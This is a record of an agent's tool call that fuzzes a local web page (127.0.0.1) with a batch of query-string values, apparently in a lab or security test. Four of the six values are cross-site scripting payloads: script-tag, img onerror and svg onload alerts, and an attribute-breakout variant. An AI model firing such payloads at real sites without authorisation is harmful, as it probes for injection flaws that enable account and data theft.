# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"fuzztag":true,"keyword":"probe","max-body-size":2048,"max-requests":6,"query":{"name":"{{params(p)}}"},"timeout":10,"url":"http://127.0.0.1:32973/page","variables":{"p":["\u003cimg src=x onerror=alert('XSS')\u003e","\"\u003e\u003cimg src=x onerror=alert('XSS')\u003e","\u003csvg onload=alert('XSS')\u003e","\u003cb\u003ebold_probe\u003c/b\u003e","xss_probe_plain","\u003cscript\u003ealert('XSS')\u003c/script\u003e"]}},"identifier":"fuzz_xss_payloads_batch"}
```

